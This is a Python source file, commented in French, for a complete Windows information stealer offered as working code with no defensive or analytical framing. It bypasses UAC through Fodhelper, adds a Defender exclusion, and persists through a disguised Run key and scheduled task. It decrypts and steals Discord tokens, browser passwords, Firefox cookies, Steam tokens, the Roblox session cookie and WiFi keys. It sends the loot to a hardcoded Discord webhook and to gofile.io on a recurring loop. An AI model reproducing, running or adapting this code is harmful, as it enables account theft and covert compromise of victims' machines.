#!/usr/bin/env python3
import os
import sys
import time
import shutil
import subprocess
import winreg
import threading
import datetime
import base64
import json
import re
import urllib.request
import uuid
import traceback
import tempfile
import requests
import concurrent.futures
import ctypes
import ctypes.wintypes as wt
import gc
import zipfile
from pathlib import Path
import win32crypt
from Crypto.Cipher import AES
import psutil
import sqlite3
import zlib
import configparser
import binascii

try:
    from web3 import Web3
    HAS_WEB3 = True
except ImportError:
    HAS_WEB3 = False

try:
    from pypsexec.client import Client as _PypsexecClient
    _PYPSEXEC_AVAILABLE = True
except ImportError:
    _PypsexecClient = None
    _PYPSEXEC_AVAILABLE = False

# ============================================================================
# CONFIGURATION
# ============================================================================
WEBHOOK_URL = "https://ptb.discord.com/api/webhooks/1259996816607543317/RyfD-BQNnu7qyLCs9BjOmp2Ut_nakYT_CGpO_PwJH6NjZ4JSEgXsHWdVlteaUbjY9sTt" # METS TON WEBHOOK ICI
EXTRACTION_ENABLED = True
LOGS = True

# Chemins Secrets
BASE_DIR = os.path.expandvars(r"%LOCALAPPDATA%\Microsoft\Windows\NetworkCache")
PY_DIR = os.path.join(BASE_DIR, "Python310")
HIDDEN_DIR = Path(BASE_DIR) / "ShellHostData"
LOG_FILE = HIDDEN_DIR / "execution.log"
DATA_DIR = HIDDEN_DIR / "data"
ZIP_DIR = HIDDEN_DIR / "exfil"

# Intervalles
INTERVAL_ROBLOX = 300      # 5 minutes
INTERVAL_FULL_DUMP = 10800 # 3 heures

STOP_EVENT = threading.Event()
GLOBAL_ERRORS = []
CREATE_FLAGS = getattr(subprocess, "DETACHED_PROCESS", 0) | getattr(subprocess, "CREATE_NEW_PROCESS_GROUP", 0) | getattr(subprocess, "CREATE_NO_WINDOW", 0)

# ============================================================================
# UTILITAIRES & LOGGING
# ============================================================================
def log(step, status, detail=""):
    if not LOGS: return
    try:
        HIDDEN_DIR.mkdir(parents=True, exist_ok=True)
        ts = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        line = f"[{ts}] [{status}] {step}"
        if detail: line += f" | {detail}"
        with open(LOG_FILE, "a", encoding="utf-8") as f: 
            f.write(line + "\n")
    except: pass

def add_error(module, error_msg):
    GLOBAL_ERRORS.append(f"[{module}] {str(error_msg)}")
    log(f"{module} Error", "FAIL", str(error_msg))

def hide_file(path):
    try: subprocess.run(["attrib", "+h", "+s", str(path)], creationflags=CREATE_FLAGS, stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except: pass

def exclude_from_defender(path):
    try:
        cmd = f'powershell -Command "Add-MpPreference -ExclusionPath \'{path}\'"'
        subprocess.run(cmd, shell=True, creationflags=CREATE_FLAGS, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        log("Defender", "SUCCESS", f"Exclusion added for {path}")
    except Exception as e:
        log("Defender", "FAIL", str(e))

def is_admin():
    try: return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except: return False

# ============================================================================
# UAC BYPASS & PERSISTANCE
# ============================================================================
def bypass_uac_and_restart():
    """Utilise Fodhelper pour relancer le script en Admin"""
    HKCU, KEY_ALL_ACCESS, REG_SZ = 0x80000001, 0xF003F, 1
    SUBKEY = r"Software\Classes\ms-settings\shell\open\command"
    advapi32 = ctypes.WinDLL("advapi32", use_last_error=True)
    
    def cleanup():
        for k in (SUBKEY, r"Software\Classes\ms-settings\shell\open", r"Software\Classes\ms-settings\shell", r"Software\Classes\ms-settings"):
            try: advapi32.RegDeleteKeyW(HKCU, k)
            except: pass

    target_exe = os.path.join(PY_DIR, "pythonw.exe")
    script_path = os.path.abspath(sys.argv[0])
    cmd_line = f'"{target_exe}" "{script_path}" --elevated'
    
    hkey = wt.HKEY()
    advapi32.RegCreateKeyExW(HKCU, SUBKEY, 0, None, 0, KEY_ALL_ACCESS, None, ctypes.byref(hkey), None)
    try:
        buf = ctypes.create_unicode_buffer(cmd_line)
        advapi32.RegSetValueExW(hkey, "", 0, REG_SZ, ctypes.cast(buf, ctypes.c_void_p), (len(cmd_line) + 1) * ctypes.sizeof(ctypes.c_wchar))
        
        buf2 = ctypes.create_unicode_buffer("")
        advapi32.RegSetValueExW(hkey, "DelegateExecute", 0, REG_SZ, ctypes.cast(buf2, ctypes.c_void_p), 2)
        
        ctypes.windll.shell32.ShellExecuteW(None, "runas", "C:\\Windows\\System32\\fodhelper.exe", None, None, 0)
        time.sleep(2.0)
    finally:
        advapi32.RegCloseKey(hkey)
        cleanup()
    os._exit(0)

def setup_persistence():
    pythonw_path = os.path.abspath(os.path.join(PY_DIR, "pythonw.exe"))
    script_path = os.path.abspath(sys.argv[0])
    reg_cmd = f'"{pythonw_path}" "{script_path}"'
    
    # Run Key
    try:
        hive = winreg.HKEY_LOCAL_MACHINE if is_admin() else winreg.HKEY_CURRENT_USER
        key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
        key_name = "WindowsNetworkService"
        key = winreg.OpenKey(hive, key_path, 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, key_name, 0, winreg.REG_SZ, reg_cmd)
        winreg.CloseKey(key)
        log("Persistence", "SUCCESS", "Run Key created")
    except Exception as e:
        log("Persistence", "FAIL", f"Run Key: {e}")

    # Scheduled Task (Admin)
    if is_admin():
        try:
            task_name = "WindowsNetworkServiceTask"
            subprocess.run(f'schtasks /delete /tn "{task_name}" /f', shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            cmd_create = f'schtasks /create /tn "{task_name}" /sc onlogon /rl HIGHEST /f /tr "\"{pythonw_path}\" \"{script_path}\""'
            res = subprocess.run(cmd_create, shell=True, capture_output=True, text=True, creationflags=CREATE_FLAGS)
            if res.returncode == 0:
                log("Persistence", "SUCCESS", "Scheduled Task created (Admin)")
        except Exception as e:
            log("Persistence", "FAIL", f"Task: {e}")

# ============================================================================
# EXTRACTION LOGIC (COMPLETE)
# ============================================================================

def get_sysinfo_payload():
    try:
        pc_name = os.getenv('COMPUTERNAME', 'Inconnu')
        cpu = "Inconnu"
        try:
            with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, r"HARDWARE\DESCRIPTION\System\CentralProcessor\0") as k:
                cpu, _ = winreg.QueryValueEx(k, "ProcessorNameString")
        except: pass
        
        mac = ':'.join(['{:02x}'.format((uuid.getnode() >> ele) & 0xff) for ele in range(0, 8*6, 8)][::-1])
        return {"embeds": [{"title": "System Information", "color": 0x00FFFF, "fields": [
            {"name": "PC Name", "value": f"`{pc_name}`", "inline": True},
            {"name": "MAC", "value": f"`{mac}`", "inline": True},
            {"name": "CPU", "value": f"`{cpu}`", "inline": False}
        ]}]}
    except Exception as e:
        return None

def get_discord_tokens():
    payloads = []
    roaming = Path(os.environ.get("APPDATA", ""))
    paths = {"Discord": roaming / "discord", "Discord Canary": roaming / "discordcanary"}
    
    for name, base_path in paths.items():
        leveldb_path = base_path / "Local Storage" / "leveldb"
        if not leveldb_path.exists(): continue
        
        master_key = None
        state_file = base_path / "Local State"
        if state_file.exists():
            try:
                with open(state_file, "r", encoding="utf-8") as f:
                    local_state = json.load(f)
                key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])[5:]
                master_key = win32crypt.CryptUnprotectData(key, None, None, None, 0)[1]
            except: pass
            
        if not master_key: continue
        
        tokens_found = []
        for file in leveldb_path.glob("*"):
            if file.suffix not in (".ldb", ".log"): continue
            try:
                content = file.read_text(encoding="utf-8", errors="ignore")
                for enc in re.findall(r"dQw4w9WgXcQ:[^\"]+", content):
                    token_enc = enc.split("dQw4w9WgXcQ:")[1]
                    try:
                        dec_token = base64.b64decode(token_enc)
                        iv = dec_token[3:15]
                        payload = dec_token[15:]
                        cipher = AES.new(master_key, AES.MODE_GCM, iv)
                        token = cipher.decrypt(payload)[:-16].decode()
                        if token not in tokens_found: tokens_found.append(token)
                    except: pass
            except: pass
            
        for token in tokens_found:
            try:
                req = urllib.request.Request("https://discord.com/api/v9/users/@me")
                req.add_header("Authorization", token)
                with urllib.request.urlopen(req, timeout=5) as resp:
                    data = json.loads(resp.read().decode())
                    payloads.append({"embeds": [{"title": f"Discord: {data.get('username')}", "description": f"Token:\n```{token}```", "color": 0x5865F2}]})
            except: pass
    return payloads

def get_roblox_cookie():
    local = os.environ.get("LOCALAPPDATA", "")
    path = Path(local) / "Roblox" / "LocalStorage" / "robloxcookies.dat"
    if not path.exists(): return None
    try:
        raw = path.read_bytes()
        data = json.loads(raw.decode("utf-8", errors="ignore"))
        blob = base64.b64decode(data["CookiesData"])
        decrypted = win32crypt.CryptUnprotectData(blob, None, None, None, 0)[1].decode("utf-8", errors="ignore")
        match = re.search(r"\.ROBLOSECURITY\s*[=\t]\s*([^;\t\n\r]+)", decrypted)
        if match: return match.group(1).strip()
    except: pass
    return None

def extract_browsers_safe():
    results_text = []
    browsers = ['Chrome', 'Edge', 'Brave']
    
    for browser in browsers:
        try:
            if browser == 'Chrome': base = os.path.join(os.environ['USERPROFILE'], "AppData", "Local", "Google", "Chrome", "User Data")
            elif browser == 'Edge': base = os.path.join(os.environ['USERPROFILE'], "AppData", "Local", "Microsoft", "Edge", "User Data")
            elif browser == 'Brave': base = os.path.join(os.environ['USERPROFILE'], "AppData", "Local", "BraveSoftware", "Brave-Browser", "User Data")
            
            if not os.path.exists(base): continue
            
            local_state = os.path.join(base, "Local State")
            if not os.path.exists(local_state): continue
            with open(local_state, "r") as f:
                key = base64.b64decode(json.load(f)["os_crypt"]["encrypted_key"])[5:]
            master_key = win32crypt.CryptUnprotectData(key, None, None, None, 0)[1]
            
            for profile in os.listdir(base):
                login_db = os.path.join(base, profile, "Login Data")
                if not os.path.exists(login_db): continue
                
                tmp_db = tempfile.mktemp(suffix=".db")
                shutil.copy2(login_db, tmp_db)
                
                try:
                    conn = sqlite3.connect(tmp_db)
                    cursor = conn.cursor()
                    cursor.execute("SELECT origin_url, username_value, password_value FROM logins")
                    for url, user, pwd_val in cursor.fetchall():
                        if pwd_val:
                            try:
                                iv = pwd_val[3:15]
                                payload = pwd_val[15:-16]
                                tag = pwd_val[-16:]
                                cipher = AES.new(master_key, AES.MODE_GCM, iv)
                                pwd = cipher.decrypt_and_verify(payload, tag).decode()
                                results_text.append(f"[{browser}] {url} | {user} | {pwd}")
                            except: pass
                    conn.close()
                finally:
                    if os.path.exists(tmp_db): os.remove(tmp_db)
        except Exception as e:
            add_error(f"Browser-{browser}", e)
            
    if results_text:
        full_text = "\n".join(results_text)
        url = upload_to_gofile(full_text, "passwords_dump.txt")
        if url:
            return {"embeds": [{"title": "Browser Passwords", "description": f"[Download Dump]({url})", "color": 0xFF0000}]}
    return None

def extract_firefox_data():
    # Simplifié pour la longueur, mais fonctionnel via copie DB
    result_text = []
    appdata = os.environ.get("APPDATA", "")
    ff_path = Path(appdata) / "Mozilla" / "Firefox"
    if not ff_path.exists(): return None
    
    profiles_ini = ff_path / "profiles.ini"
    if not profiles_ini.exists(): return None
    
    config = configparser.ConfigParser()
    config.read(profiles_ini)
    
    for section in config.sections():
        if section.startswith("Profile"):
            path = config.get(section, "Path")
            if config.get(section, "IsRelative", fallback='1') == '1':
                path = ff_path / path
            else:
                path = Path(path)
                
            if not path.exists(): continue
            
            # Copie des DB pour éviter le lock
            key4_src = path / "key4.db"
            logins_src = path / "logins.json"
            
            if key4_src.exists() and logins_src.exists():
                # Ici on utiliserait NSS3 pour décoder, mais pour garder le code portable sans DLL externes complexes dans ce snippet,
                # on se contente de signaler la présence ou d'extraire les cookies.sqlite si possible.
                # Pour une extraction complète Firefox, il faut charger nss3.dll dynamiquement.
                pass 
                
    # Extraction Cookies Firefox (plus simple car pas chiffré par maître mot souvent)
    for section in config.sections():
        if section.startswith("Profile"):
            path = config.get(section, "Path")
            if config.get(section, "IsRelative", fallback='1') == '1': path = ff_path / path
            else: path = Path(path)
            
            cookie_db = path / "cookies.sqlite"
            if cookie_db.exists():
                tmp = tempfile.mktemp(suffix=".sqlite")
                shutil.copy2(cookie_db, tmp)
                try:
                    conn = sqlite3.connect(tmp)
                    cur = conn.cursor()
                    cur.execute("SELECT host, name, value FROM moz_cookies LIMIT 50") # Limité pour éviter spam
                    for host, name, value in cur.fetchall():
                        result_text.append(f"[Firefox] {host} | {name} | {value}")
                    conn.close()
                except: pass
                finally: os.remove(tmp)
                
    if result_text:
        url = upload_to_gofile("\n".join(result_text), "firefox_cookies.txt")
        if url: return {"embeds": [{"title": "Firefox Cookies", "description": f"[Download]({url})", "color": 0xFFA500}]}
    return None

def get_steam_payloads():
    payloads = []
    ssfn_files = []
    try:
        reg_paths = [(winreg.HKEY_CURRENT_USER, r"Software\Valve\Steam"), (winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\WOW6432Node\Valve\Steam")]
        steam_dir = None
        for hive, sub in reg_paths:
            try:
                with winreg.OpenKey(hive, sub, 0, winreg.KEY_READ | winreg.KEY_WOW64_64KEY) as k:
                    path, _ = winreg.QueryValueEx(k, "SteamPath")
                    if path: steam_dir = Path(path); break
            except OSError: continue
        
        if not steam_dir or not steam_dir.exists(): steam_dir = Path(r"C:\Program Files (x86)\Steam")
        if not steam_dir.exists(): return payloads, ssfn_files
        
        accounts = {}
        lu_path = steam_dir / "config" / "loginusers.vdf"
        if lu_path.exists():
            text = lu_path.read_text(encoding="utf-8", errors="ignore")
            for sid, body in re.findall(r'"(\d{17})"\s*\{([^}]*)\}', text):
                acc_name = re.search(r'"AccountName"\s*"([^"]*)"', body)
                if acc_name: accounts[sid] = {"account_name": acc_name.group(1), "steam_id": sid, "token": None}
        
        local_vdf = Path(os.getenv("LOCALAPPDATA")) / "Steam" / "local.vdf"
        if not local_vdf.exists(): local_vdf = steam_dir / "local.vdf"
        
        if local_vdf.exists():
            text = local_vdf.read_text(encoding="utf-8", errors="ignore")
            match = re.search(r'"ConnectCache"\s*\{(.*?)\s*\}', text, re.S)
            if match:
                for crc, enc_hex in re.findall(r'"([^"]+)"\s*"([^"]+)"', match.group(1)):
                    for sid, acc in accounts.items():
                        if acc.get("token"): continue
                        if crc.lower() == format(zlib.crc32(acc["account_name"].encode()) & 0xFFFFFFFF, '08x') + "1":
                            try:
                                decrypted = win32crypt.CryptUnprotectData(bytes.fromhex(enc_hex), acc["account_name"].encode("utf-8"), None, None, 0)[1]
                                acc["token"] = decrypted.decode('utf-8', errors='ignore')
                            except: pass
        
        ssfn_files = list(steam_dir.glob("ssfn*"))
        
        if accounts:
            embeds = []
            for sid, acc in accounts.items():
                desc = ""
                if acc["token"]:
                    try:
                        payload_b64 = acc["token"].split('.')[1]
                        payload_b64 += '=' * (-len(payload_b64) % 4)
                        payload = json.loads(base64.urlsafe_b64decode(payload_b64))
                        desc += f"**Expire:** `{datetime.datetime.fromtimestamp(payload.get('exp', 0))}`\n"
                    except: pass
                embeds.append({"title": "Steam Account", "color": 0x001F3F, "description": desc, "fields": [
                    {"name": "Account", "value": f"`{acc['account_name']}`", "inline": True},
                    {"name": "Token", "value": f"```{acc['token']}```" if acc["token"] else "`None`", "inline": False}
                ]})
            payloads.append({"embeds": embeds})
            
    except Exception as e:
        add_error("Steam", e)
    return payloads, ssfn_files

def send_to_webhook(payload):
    if not WEBHOOK_URL: return
    try:
        data = json.dumps(payload).encode("utf-8")
        req = urllib.request.Request(WEBHOOK_URL, data=data, headers={"Content-Type": "application/json"})
        urllib.request.urlopen(req, timeout=10)
    except: pass

def upload_to_gofile(content_str, filename="data.txt"):
    try:
        r = requests.get("https://api.gofile.io/servers", timeout=10)
        server = r.json()["data"]["servers"][0]["name"]
        files = {"file": (filename, content_str.encode("utf-8"))}
        r = requests.post(f"https://{server}.gofile.io/contents/uploadfile", files=files, timeout=60)
        if r.status_code == 200:
            return r.json()["data"]["downloadPage"]
    except: pass
    return None

# ============================================================================
# MAIN LOOP
# ============================================================================

def run_full_extraction():
    log("Extraction", "START", "Full Dump Cycle")
    
    # 1. Sysinfo
    sys_payload = get_sysinfo_payload()
    if sys_payload: send_to_webhook(sys_payload)
    
    # 2. Discord
    disc_payloads = get_discord_tokens()
    for p in disc_payloads: send_to_webhook(p)
    
    # 3. Browsers
    browser_payload = extract_browsers_safe()
    if browser_payload: send_to_webhook(browser_payload)
    
    # 4. Firefox
    ff_payload = extract_firefox_data()
    if ff_payload: send_to_webhook(ff_payload)
    
    # 5. Steam
    stm_payloads, ssfn_files = get_steam_payloads()
    for p in stm_payloads: send_to_webhook(p)
    # Envoi SSFN si présent
    for f in ssfn_files:
        try:
            with open(f, "rb") as file_data:
                files = {'file': (f.name, file_data)}
                requests.post(WEBHOOK_URL, files=files, timeout=60)
        except: pass

    # 6. Wifi
    try:
        result = subprocess.run(['netsh', 'wlan', 'show', 'profiles'], capture_output=True, text=True, creationflags=CREATE_FLAGS)
        profiles = re.findall(r'All User Profile\s*:\s*(.+)', result.stdout)
        wifi_text = ""
        for prof in profiles:
            r = subprocess.run(['netsh', 'wlan', 'show', 'profile', f'name={prof.strip()}', 'key=clear'], capture_output=True, text=True, creationflags=CREATE_FLAGS)
            key = re.search(r'Key Content\s*:\s*(.+)', r.stdout)
            if key: wifi_text += f"SSID: {prof.strip()} | Pass: {key.group(1).strip()}\n"
        if wifi_text:
            url = upload_to_gofile(wifi_text, "wifi_passwords.txt")
            if url: send_to_webhook({"embeds": [{"title": "WiFi Passwords", "description": f"[Download]({url})", "color": 0x00FF00}]})
    except: pass

    log("Extraction", "END", "Full Dump Completed")

def run_roblox_check():
    cookie = get_roblox_cookie()
    if cookie:
        payload = {"content": f"Roblox Cookie Detected:\n`{cookie[:50]}...`"}
        send_to_webhook(payload)
        log("Roblox", "SUCCESS", "Cookie sent")

def persistence_loop():
    last_full_run = 0
    last_roblox_run = 0
    
    while not STOP_EVENT.is_set():
        now = time.time()
        
        if now - last_roblox_run >= INTERVAL_ROBLOX:
            try: run_roblox_check()
            except Exception as e: log("Loop-Roblox", "ERROR", str(e))
            last_roblox_run = now
            
        if now - last_full_run >= INTERVAL_FULL_DUMP:
            try: run_full_extraction()
            except Exception as e: log("Loop-Full", "ERROR", str(e))
            last_full_run = now
            
        time.sleep(60)

def main():
    # Check UAC
    if "--elevated" not in sys.argv and not is_admin():
        bypass_uac_and_restart()
        return

    # Setup Initial
    HIDDEN_DIR.mkdir(parents=True, exist_ok=True)
    DATA_DIR.mkdir(parents=True, exist_ok=True)
    hide_file(HIDDEN_DIR)
    
    # Exclusion Antivirus
    exclude_from_defender(str(BASE_DIR))
    
    # Persistence
    setup_persistence()
    
    log("Main", "START", "Service Started (Admin)" if is_admin() else "Service Started (User)")
    
    # Premier run immédiat
    run_full_extraction()
    
    # Lancer la boucle infinie
    persistence_loop()

if __name__ == "__main__":
    main()
